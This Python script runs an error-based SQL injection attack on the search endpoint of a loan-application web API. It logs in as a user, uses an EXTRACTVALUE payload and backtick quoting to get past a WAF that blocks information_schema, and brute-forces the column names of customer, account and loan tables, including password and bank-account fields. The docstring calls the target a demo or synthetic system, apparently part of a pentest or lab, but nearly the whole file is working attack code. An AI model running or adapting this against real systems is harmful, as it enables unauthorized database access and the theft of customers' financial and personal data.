#!/usr/bin/env python3
"""Enumerate real column names for the 4 known tables via error-based COUNT(col) existence check.
WAF blocks information_schema, so we confirm candidate columns one by one (COUNT(col) -> LEAK = exists).
Auth: sarthi.darji8. Target s15 (demo/synthetic). Paced to avoid overload."""
import subprocess, json, urllib.parse, re, time
IP="203.0.113.10"; H="s15.loan.flexicred.world"; JAR="/tmp/cols.jar"; DELAY=0.6
def curl(a,t=25):
    try: return subprocess.run(a,capture_output=True,text=True,timeout=t).stdout
    except: return ""
def login():
    curl(["curl","-sk","-m","20","-c",JAR,"--resolve",f"{H}:443:{IP}","-H","content-type: application/json",
          "-d",json.dumps({"username":"sarthi.darji8","password":"REDACTED_PASSWORD","admin":False}),f"https://{H}/api/auth/login"])
def leak(expr):
    time.sleep(DELAY)
    out=curl(["curl","-sk","-m","20","--path-as-is","--resolve",f"{H}:443:{IP}","-b",JAR,"-o","-","-w","\n%{http_code}",
              f"https://{H}/api/requests/search?q="+urllib.parse.quote(f"x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,{expr})))#",safe='')])
    body,_,code=out.rpartition("\n")
    if code.strip()=="403": return "WAF"
    m=re.search(r"XPATH syntax error: '~?([^']*)'",body)
    if m: return "OK"
    return "500" if code.strip()=="500" else code.strip()

CAND=["id","reference","applicant_name","loan_type","amount_paise","status","owner_id","customer_id",
 "user_id","account_id","purpose","tenure_months","repayment_frequency","repayment_method",
 "repayment_account","upi_id","documents","interest_rate","annual_rate","rate","created_at",
 "updated_at","submitted_at","approved_amount","channel","product_code",
 "email","pan","mobile","phone","address","dob","username","password","password_hash",
 "first_name","last_name","name","bank_name","bank_account","account_number","ifsc","role",
 "title","message","body","text","type","is_read","read","balance","currency","kyc_status","verified"]
TABLES=["loan_requests","customers","notifications","accounts"]
login()
result={}
for t in TABLES:
    cols=[]
    for c in CAND:
        r=leak(f"(SELECT COUNT({c}) FROM shop_s15.{t})")
        if r=="OK": cols.append(c)
        elif r=="WAF":
            r2=leak(f"(SELECT COUNT(`{c}`) FROM shop_s15.{t})")
            if r2=="OK": cols.append(c)
    result[t]=cols
    print(f"{t} ({len(cols)}): {', '.join(cols)}", flush=True)
json.dump(result, open("/tmp/cols.json","w"), indent=1)
print("\nsaved /tmp/cols.json", flush=True)
